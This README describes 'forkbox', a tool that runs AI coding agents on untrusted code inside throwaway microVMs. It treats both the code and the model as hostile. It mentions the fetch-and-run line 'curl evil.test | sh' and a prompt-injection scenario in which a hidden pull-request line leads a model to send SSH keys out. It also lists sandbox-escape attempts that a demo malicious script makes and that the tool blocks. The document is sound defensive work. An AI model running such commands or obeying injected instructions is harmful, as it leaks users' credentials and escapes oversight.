# forkbox

**Let AI agents work on code you don't trust. Get back a patch, not a breach.**

forkbox runs a coding agent on any repository inside a throwaway virtual machine. The agent can install packages, run the tests and fix the bug. It cannot reach your files, your keys or your network. You get one patch to review and a log of everything it tried.

```console
$ forkbox run --source ./suspicious-pr --task "Fix the rounding bug in toCents"

verify    npm test passed
patch     patch.untrusted.diff (untrusted, review before applying)
files     src/amount.js
agent     "toCents rounded down; it now rounds to the nearest cent"
```

## The problem

A coding agent runs strangers' code with your access. One `npm install` can run a script that reads your SSH keys. One line hidden in a pull request can talk the model into sending them somewhere.

Asking the model to be careful is not a security control. Asking you to approve every command is not one either, because people stop reading the prompts.

## The idea

**Treat both the code and the model as hostile, and let neither decide anything.** The agent proposes. Fixed rules decide. A separate machine does the work.

![forkbox architecture](docs/architecture.svg)

| You get | Because |
| --- | --- |
| **Your machine stays out of reach** | Each run gets its own VM and its own Linux kernel, deleted afterwards |
| **Keys that cannot leak from the sandbox** | They are never in it. forkbox adds them on your side, on the way out |
| **No quiet phone calls** | The VM has no network card. Requests pass an allowlist, and tests run fully offline |
| **A patch you can review** | CI, build and hook files are off limits, and the patch is always marked untrusted |
| **Proof of what happened** | Approvals and denials are logged on your side, where the sandbox cannot edit them |

## See an attack fail

The example repository has a real bug and a malicious install script. The agent fixes the bug while the script tries to break out:

```text
metadata: blocked          asks the cloud for its credentials
unlisted host: blocked     sends data to a stranger's server
connect tunnel: blocked    hides traffic in a tunnel
direct socket: blocked     goes around the proxy
rootfs write: blocked      changes the system
agent memory: blocked      reads the sandbox's own controller
agent stdout: blocked      forges its replies
```

This is a real run, and an automated test repeats it. It takes about five seconds on a Windows laptop, including starting the VM.

## Isn't this just a Firecracker wrapper?

No. [Firecracker](https://firecracker-microvm.github.io) is the wall, and we use it as it is. A wall does not know that `curl evil.test | sh` is a bad idea, that a patch edits your CI pipeline, or that a package mirror needs a key the code must never see.

| | Container | Bare microVM | forkbox |
| --- | --- | --- | --- |
| Code gets its own kernel | No | Yes | Yes |
| Each agent command checked against policy | You build it | You build it | Yes |
| Outbound requests checked by host, method and path | You build it | You build it | Yes |
| Keys used without entering the sandbox | You build it | You build it | Yes |
| Results checked before they reach you | You build it | You build it | Yes |

Starting and stopping VMs is about 500 of forkbox's 5,700 lines of Rust. The rest is the part you would otherwise build yourself.

## Who it is for

- **Teams reviewing outside pull requests** who want an agent to build, test and repair them safely.
- **Companies putting agents on private code** who need to show what the agent could and could not do.
- **Platforms running agents for customers** who need one tenant's code kept away from the next.

It runs on your own hardware. Code goes to no sandbox vendor. The model does see the files and output the agent reads.

## Try it

You need Linux with KVM, or Windows with WSL2. [Set up the microVM](docs/setup.md) once, then run the attack above. It needs no API key:

```sh
forkbox run --source examples/hostile-pr --task demo --script examples/plans/repair.json
```

To use Claude on your own code:

```sh
ant auth login   # or set ANTHROPIC_API_KEY, ant CLI: https://platform.claude.com/docs/en/cli-sdks-libraries/cli/quickstart
forkbox run --source ./repo --task "Fix the rounding bug in toCents"
```

Each run leaves a folder with the patch, the host log, and the sandbox's own output kept apart as untrusted.

## Agents that know what they are doing

forkbox ships with [skills](docs/skills.md) for finding the cause, making a small fix, proving it with a test, handling errors and closing security holes, backed by OWASP cheat sheets chosen for JavaScript and Node code. Skills are advice. They never grant permission.

## Where it stands

forkbox is early. This is what is true today:

| Works, and is tested in a real VM | Not there yet |
| --- | --- |
| Every box in the diagram except the vault, which has unit tests only | Tested on WSL2 only, not on a bare Linux server |
| JavaScript projects | Other languages |
| Scripted agent runs | A measured run with live Claude |
| One run, one VM, clean teardown | Host CPU limits and tenant quotas for hosting |

Next: fast start from snapshots, then forking a running sandbox to try several fixes at once and keep the best.

No sandbox is perfect. A flaw in KVM or Firecracker would still matter, so forkbox keeps the network, key and file checks outside the VM. [How it works, and its known limits](docs/architecture.md).

## License

[MIT](LICENSE.md), © 2027 [Krish Soni](https://krishsoni.co). The bundled OWASP cheat sheets keep their own license, [CC BY-SA 4.0](harness/skills/security-fix/references/owasp/NOTICE).
